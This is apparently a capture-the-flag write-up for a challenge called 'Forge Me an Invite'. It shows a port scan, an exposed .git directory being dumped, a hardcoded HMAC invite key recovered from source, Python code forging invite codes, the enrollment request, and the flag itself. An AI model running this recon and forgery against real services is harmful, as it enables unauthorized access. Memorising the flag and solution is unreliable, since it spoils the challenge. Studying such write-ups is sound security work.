# Flag 2 — Forge Me an Invite (150 pts)

**Flag:** `pwn{143dbfe536d2913a05c803c9e385aef0}`

## Objective
Enroll into the GhostTalk operator messaging app (foothold), which requires a
partner "invite code" you are not given.

## Recon
The origin IP from Flag 1 (`162.243.72.135`, svc=messaging) exposed only tcp/22
and **tcp/50505** on a full scan:
```
nmap -Pn -n --open -p- 162.243.72.135   # -> 22, 50505
```
Port 50505 = **GhostTalk 2.4** (nginx → Flask). Login page offers operator sign-in
and affiliate "enroll" (email + invite code `GA-...`).

## The break: exposed .git
```
curl http://162.243.72.135:50505/.git/HEAD        # 200: "ref: refs/heads/master"
```
Dumped the repo by walking the single commit's tree (see gitdump.py), recovering
`app.py`, `signing.py`, templates.

## Vulnerability
`app.py` mints invites with a **hardcoded build-time key**:
```python
INVITE_KEY = b"gh0st-affil-invites-2026Q4"
def mint_invite(email):
    tag = hmac.new(INVITE_KEY, ("affiliate|"+email).encode(),
                   hashlib.sha256).hexdigest()[:20]
    return "GA-" + tag
```
With the key leaked, an invite can be forged for *any* email.

## Exploit
```python
import hmac, hashlib
email = "operator7@ghostpro.to"
code  = "GA-" + hmac.new(b"gh0st-affil-invites-2026Q4",
         ("affiliate|"+email).encode(), hashlib.sha256).hexdigest()[:20]
# -> GA-15cb412ba0ea261c6ef5
```
```
POST /enroll   email=operator7@ghostpro.to&invite=GA-15cb412ba0ea261c6ef5
-> 302 /dashboard  (Set-Cookie: gm_session=...)
```
The dashboard renders the foothold flag (`flags["L1"]`).

## Result
`pwn{143dbfe536d2913a05c803c9e385aef0}`

## Key technique
Exposed `.git` → source disclosure → hardcoded HMAC secret → invite forgery.
